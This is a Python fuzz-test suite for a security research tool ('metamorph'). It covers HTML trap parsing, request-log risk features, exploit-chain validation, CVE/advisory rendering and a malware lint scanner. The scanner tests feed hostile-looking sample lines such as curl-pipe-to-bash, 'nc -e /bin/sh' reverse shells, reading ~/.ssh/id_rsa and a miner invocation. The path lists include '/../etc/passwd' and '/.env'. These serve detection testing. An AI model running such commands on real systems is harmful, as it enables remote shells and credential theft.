"""Seeded deterministic property and fuzz tests (200+ inputs per parser/validator)."""

from __future__ import annotations

import json
import math
import os
import random
import re
import string
import time
import types
import unittest
from typing import Any
from unittest import mock

from _helpers import _HermeticTestCase, mm


class PropertyFuzzTests(_HermeticTestCase):
    def test_fuzz_trap_parser_220_seeded_adversarial_inputs(self) -> None:
        rng = random.Random(202601)
        tokens = [
            "<!--",
            "-->",
            "<script type='application/ld+json'>",
            "</script>",
            "<a href='/x' hidden>",
            "<a style='display:none' href='/h'>",
            "<a style='opacity:0.5' href='/v'>",
            "</a>",
            "<div aria-hidden='true'>",
            "</div>",
            "<script ",
            ">",
            "text words ",
            '{"@type":"Dataset"}',
        ]
        started = time.perf_counter()
        for i in range(220):
            if i % 20 == 0:
                html = "<p>a</p>" + "<!--" * 80 + "<a href='/tail'>t</a>" + "end"
            else:
                parts = [rng.choice(tokens) for _ in range(rng.randint(0, 45))]
                html = "".join(parts)
            parser = mm.TrapParser()
            parser.feed(html)
            parser.close()
            self.assertIsInstance(parser.words, int)
            self.assertGreaterEqual(parser.words, 0)
            self.assertTrue(set(parser.hidden_links) <= set(parser.links))
        self.assertLess(time.perf_counter() - started, 1.5)

    def test_fuzz_exposure_features_220_seeded_logs_and_streaming_parity(self) -> None:
        rng = random.Random(202602)
        uas = [
            "",
            mm.STEALTH_PERSONA_DEFAULT["user_agent"],
            "curl/8.5",
            "Googlebot/2.1",
            "Mozilla/5.0 Firefox/130.0",
            "Mozilla/5.0 Android Mobile",
        ]
        methods = ["GET", "POST", "HEAD", "PUT", "DELETE", "OPTIONS", "PATCH", "CUSTOM"]
        paths = [
            "/",
            "/assets/app.js",
            "/api/v2/items",
            "/login",
            "/admin/x",
            "/.env",
            "/cart",
            "/products/1",
            "/../etc/passwd",
        ]
        weird_ts: list[Any] = [None, "bad", True, float("nan"), float("inf"), -500]

        for case in range(220):
            # Include sessions >32 events to exercise sliding window eviction thoroughly.
            n = 36 if case % 40 == 0 else rng.randint(0, 7)
            reqs: list[dict[str, Any]] = []
            ts = 1000
            for idx in range(n):
                if rng.random() < 0.1:
                    raw_ts: Any = rng.choice(weird_ts)
                else:
                    ts += rng.randint(-2000, 15000)
                    raw_ts = ts
                hdrs: dict[str, Any] = {"user-agent": rng.choice(uas)}
                if rng.random() < 0.5:
                    hdrs["referer"] = "https://shop.example/"
                if rng.random() < 0.5:
                    hdrs["cookie"] = "sid=abc"
                if rng.random() < 0.3:
                    hdrs["sec-ch-ua"] = '"Chromium";v="136"'
                reqs.append(
                    {
                        "ts_ms": raw_ts,
                        "method": rng.choice(methods),
                        "path": rng.choice(paths) + (f"/{idx}" if rng.random() < 0.4 else ""),
                        "query": "?a=1&consumer_key=k&consumer_secret=s" if rng.random() < 0.2 else "",
                        "status": rng.choice([200, 404, 403, 429, None, "bad"]),
                        "headers": hdrs,
                    }
                )
            full = mm.exposure_features(reqs, include_events=True)
            streamed = mm.exposure_features(reqs, include_events=False)
            self.assertEqual(full["summary"], streamed["summary"])
            self.assertEqual(full["ua_families"], streamed["ua_families"])
            self.assertEqual(full["has_ua_coherence_mismatch"], streamed["has_ua_coherence_mismatch"])
            s = full["summary"]
            self.assertEqual(s["events"], n)
            for ratio_key in (
                "novel_path_ratio",
                "static_ratio",
                "referer_ratio",
                "cookie_ratio",
                "post_ratio",
                "api_ratio",
                "auth_ratio",
                "query_auth_ratio",
                "ua_switch_ratio",
                "status_4xx_ratio",
            ):
                self.assertGreaterEqual(s[ratio_key], 0.0)
                self.assertLessEqual(s[ratio_key], 1.0)
            self.assertEqual(
                mm.exposure_risks(full["summary"], full["events"]),
                mm.exposure_risks(
                    streamed["summary"],
                    streamed["events"],
                    ua_families=streamed["ua_families"],
                    has_ua_coherence_mismatch=streamed["has_ua_coherence_mismatch"],
                ),
            )

    def test_fuzz_validate_chain_220_seeded_graphs_and_2000_node_chain(self) -> None:
        rng = random.Random(202603)

        def mk_link(i: int, rel: float) -> dict[str, Any]:
            return {
                "id": f"L{i}",
                "layer": "L5",
                "boundary": "b",
                "primitive": "p",
                "consumer": "c",
                "detection": "d",
                "reliability": rel,
                "mitigations": [{"name": "ASLR", "status": "bypassed"}],
            }

        for _ in range(220):
            n = rng.randint(1, 10)
            links = [mk_link(i, 0.99) for i in range(n)]
            mode = rng.choice(["dag", "cycle", "disconnected", "bad_rel"])
            edges: list[list[str]] = []
            if mode == "dag":
                for i in range(n - 1):
                    edges.append([f"L{i}", f"L{i + 1}"])
                    if i + 2 < n and rng.random() < 0.3:
                        edges.append([f"L{i}", f"L{i + 2}"])
                errs, prod = mm.validate_chain(
                    {"schema": "metamorph/chain@1", "links": links, "edges": edges}
                )
                self.assertEqual(errs, [])
                self.assertAlmostEqual(prod, 0.99**n, places=6)
            elif mode == "cycle" and n >= 2:
                edges = [[f"L{i}", f"L{(i + 1) % n}"] for i in range(n)]
                errs, _ = mm.validate_chain(
                    {"schema": "metamorph/chain@1", "links": links, "edges": edges}
                )
                self.assertTrue(any("cycle" in e for e in errs))
            elif mode == "disconnected" and n >= 3:
                edges = [["L0", "L1"]]
                errs, _ = mm.validate_chain(
                    {"schema": "metamorph/chain@1", "links": links, "edges": edges}
                )
                self.assertTrue(any("disconnected" in e for e in errs))
            else:
                links[0]["reliability"] = rng.choice([-0.1, 1.2, float("nan"), True, "x"])
                errs, prod = mm.validate_chain(
                    {"schema": "metamorph/chain@1", "links": links, "edges": [[f"L{i}", f"L{i + 1}"] for i in range(n - 1)]}
                )
                self.assertTrue(errs)
                self.assertEqual(prod, 0.0)

        # Iterative DFS handles 2,000-node DAG cleanly without RecursionError.
        deep_n = 2000
        deep_chain = {
            "schema": "metamorph/chain@1",
            "links": [mk_link(i, 1.0) for i in range(deep_n)],
            "edges": [[f"L{i}", f"L{i + 1}"] for i in range(deep_n - 1)],
        }
        errs_deep, prod_deep = mm.validate_chain(deep_chain)
        self.assertEqual(errs_deep, [])
        self.assertEqual(prod_deep, 1.0)

    def test_fuzz_parse_novelty_log_220_seeded_tables_fences_and_escaped_pipes(self) -> None:
        rng = random.Random(202604)
        real_sources = ["NVD", "OSV", "GHSA", "CVE.org", "Exploit-DB", "Vendor PSIRT"]
        placeholders = ["TBD", "N/A", "-", "REPLACE", ""]

        for _ in range(220):
            fence = rng.choice(["```", "~~~"])
            fenced_rows = rng.randint(0, 4)
            real_rows = rng.randint(0, 8)
            lines = ["# Novelty\n", "## Search log\n"]
            if fenced_rows:
                lines.append(f"{fence}markdown\n")
                lines.append("| # | Source | Query | Timestamp | Hits | Notes |\n|---|---|---|---|---|---|\n")
                lines.extend(
                    f"| {i} | FakeFenced{i} | q{i} | 2026-01-01 | 0 | nope |\n"
                    for i in range(fenced_rows)
                )
                lines.append(f"{fence}\n")
            lines.append("| # | Source | Query | Timestamp | Hits | Notes |\n|---|---|---|---|---|---|\n")
            expected_sources: set[str] = set()
            for i in range(real_rows):
                src = rng.choice(real_sources)
                expected_sources.add(src.lower())
                qry = f"foo\\|bar-{i}" if i % 2 == 0 else f"query-{i}"
                lines.append(f"| {i + 1} | {src} | {qry} | 2026-01-01T00:00:00Z | 0 | ok |\n")
            # Add placeholder rows that must NEVER be counted.
            lines.extend(
                f"| 99 | {p} | q | 2026-01-01 | 0 | skip |\n" for p in rng.sample(placeholders, k=2)
            )
            lines.append("\n## Nearest prior art\n\nnone\n")

            count, srcs = mm.parse_novelty_log("".join(lines))
            self.assertEqual(count, real_rows)
            self.assertEqual(srcs, expected_sources)

    def test_fuzz_pow_parse_challenge_220_seeded_inputs(self) -> None:
        rng = random.Random(202605)
        for i in range(220):
            kind = i % 5
            if kind == 0:
                diff = rng.randint(1, 256)
                ch = "".join(rng.choices(string.ascii_letters + string.digits, k=rng.randint(1, 32)))
                raw = json.dumps({"challenge": {"randomData": ch}, "rules": {"difficulty": diff}})
                got_ch, got_diff = mm.pow_parse_challenge(raw)
                self.assertEqual((got_ch, got_diff), (ch, diff))
            elif kind == 1:
                raw = "{invalid-json-" + str(i)
                with self.assertRaises(ValueError):
                    mm.pow_parse_challenge(raw)
            elif kind == 2:
                raw = json.dumps(rng.choice([[1, 2], "str", 123, None, True]))
                with self.assertRaises(ValueError):
                    mm.pow_parse_challenge(raw)
            elif kind == 3:
                bad_diff = rng.choice([0, -5, 257, True, False, 1.5, "8", None])
                raw = json.dumps({"challenge": "ok", "difficulty": bad_diff})
                with self.assertRaises(ValueError):
                    mm.pow_parse_challenge(raw)
            else:
                bad_ch: Any = rng.choice(["", None, 123, [], {}])
                raw = json.dumps({"challenge": bad_ch, "difficulty": 8})
                with self.assertRaises(ValueError):
                    mm.pow_parse_challenge(raw)

    def test_fuzz_has_symlink_component_200_seeded_paths(self) -> None:
        self.require_symlinks()
        from metamorph_lib import io_utils

        rng = random.Random(202606)
        base = self.make_tmp_dir()
        real_root = base / "real_root"
        real_root.mkdir()
        alias_root = base / "alias_root"
        os.symlink(real_root, alias_root)
        outside = base / "outside"
        outside.mkdir()
        (outside / "o.txt").write_text("x", encoding="utf-8")

        sub = real_root / "a" / "b"
        sub.mkdir(parents=True)
        (sub / "ok.txt").write_text("ok", encoding="utf-8")
        os.symlink(outside, real_root / "a" / "link_out")
        os.symlink(outside / "o.txt", sub / "link_file.txt")

        for _ in range(200):
            root_choice = rng.choice([real_root, alias_root])
            case = rng.choice(["safe", "dotdot_safe", "escape", "dir_sym", "file_sym", "outside"])
            if case == "safe":
                self.assertFalse(io_utils.has_symlink_component(root_choice, root_choice / "a" / "b" / "ok.txt"))
            elif case == "dotdot_safe":
                self.assertFalse(
                    io_utils.has_symlink_component(root_choice, root_choice / "a" / "b" / ".." / "b" / "ok.txt")
                )
            elif case == "escape":
                self.assertTrue(
                    io_utils.has_symlink_component(root_choice, root_choice / "a" / ".." / ".." / "outside" / "o.txt")
                )
            elif case == "dir_sym":
                self.assertTrue(
                    io_utils.has_symlink_component(root_choice, root_choice / "a" / "link_out" / "o.txt")
                )
            elif case == "file_sym":
                self.assertTrue(
                    io_utils.has_symlink_component(root_choice, root_choice / "a" / "b" / "link_file.txt")
                )
            else:
                self.assertTrue(io_utils.has_symlink_component(root_choice, outside / "o.txt"))

    def test_fuzz_lint_text_220_seeded_differential_vs_unanchored_regex(self) -> None:
        from metamorph_lib import intel as intel_mod

        rng = random.Random(202607)
        unanchored = [
            (
                name,
                re.compile(pat, 0 if name in intel_mod._CASE_SENSITIVE_LINT_RULES else re.IGNORECASE),
            )
            for name, pat, _ in mm.LINT_RULES
        ]
        snippets = [
            "int main() { return 0; }\n",
            "CuRl -s http://x.example/p | BaSh\n",
            "WGET http://x.example/a | SH\n",
            "nc -e /bin/sh 1.2.3.4 4444\n",
            "EVAL(x)\n",
            "SubProcess.Run(['id'])\n",
            "OS.SYSTEM('id')\n",
            '{"POSTINSTALL": "x"}\n',
            "setup(CMDCLASS={})\n",
            "docker run --PRIVILEGED x\n",
            "XMRIG --algo rx\n",
            "https://HOOKS.SLACK.COM/services/a/b\n",
            "https://PASTEBIN.COM/raw/abc\n",
            "cat ~/.SSH/ID_RSA\n",
            "CHMOD -R 777 /tmp/a\n",
            "chmod U+S /tmp/x\n",
            "ld_preload=/tmp/a.so ./x\n",
            "A" * 205 + "=\n",
            "\\x41" * 102 + "\n",
            "\x7fELF\x02\n",
            "\x7felf\x02\n",
            "harmless prose without triggers\n",
        ]
        for _ in range(220):
            sample = "".join(rng.choices(snippets, k=rng.randint(1, 5)))
            got_rules = {f["rule"] for f in mm.lint_text(sample)["findings"]}
            ref_rules = {name for name, rx in unanchored if rx.search(sample)}
            self.assertEqual(got_rules, ref_rules, f"anchor differential mismatch on {sample!r}")

    def test_fuzz_cmd_render_200_seeded_manifests_produce_valid_json(self) -> None:
        rng = random.Random(202608)
        alphabet = string.ascii_letters + string.digits + ' "\\\n\t{}[]<>:/'
        d = self.make_tmp_dir() / "render_fuzz"
        d.mkdir()
        out_json = d / "out.json"
        out_md = d / "out.md"

        import contextlib
        import io

        with mock.patch("os.fsync", lambda _fd: None):
            for i in range(200):
                prod = "".join(rng.choices(alphabet, k=rng.randint(1, 40)))
                build = "".join(rng.choices(alphabet, k=rng.randint(1, 20)))
                manifest = {
                    "schema": "metamorph/dossier@1",
                    "name": f"camp-{i}",
                    "created": "2026-12-24T00:00:00Z",
                    "target": {"name": prod, "build": build},
                    "extra": [1, "a", None] if i % 3 == 0 else None,
                }
                (d / "dossier.json").write_text(json.dumps(manifest), encoding="utf-8")
                if i < 2:
                    rc, _, _ = self.run_cli(
                        ["render", str(d), "--template", "cve-request.json", "--out", str(out_json)]
                    )
                else:
                    with contextlib.redirect_stdout(io.StringIO()):
                        rc = mm.cmd_render(
                            types.SimpleNamespace(
                                dir=str(d), template="cve-request.json", output=str(out_json)
                            )
                        )
                self.assertEqual(rc, 0)
                parsed = json.loads(out_json.read_text(encoding="utf-8"))
                self.assertEqual(parsed["containers"]["cna"]["affected"][0]["product"], prod)

                if i in (0, 100):
                    with contextlib.redirect_stdout(io.StringIO()):
                        rc_m = mm.cmd_render(
                            types.SimpleNamespace(
                                dir=str(d), template="advisory.md", output=str(out_md)
                            )
                        )
                    self.assertEqual(rc_m, 0)
                    self.assertIn(f"camp-{i}", out_md.read_text(encoding="utf-8"))

        # Check math finiteness helper sanity.
        self.assertTrue(math.isfinite(mm.hypothesis_ev({"probability": 0.5, "impact": 3})))


if __name__ == "__main__":
    unittest.main()
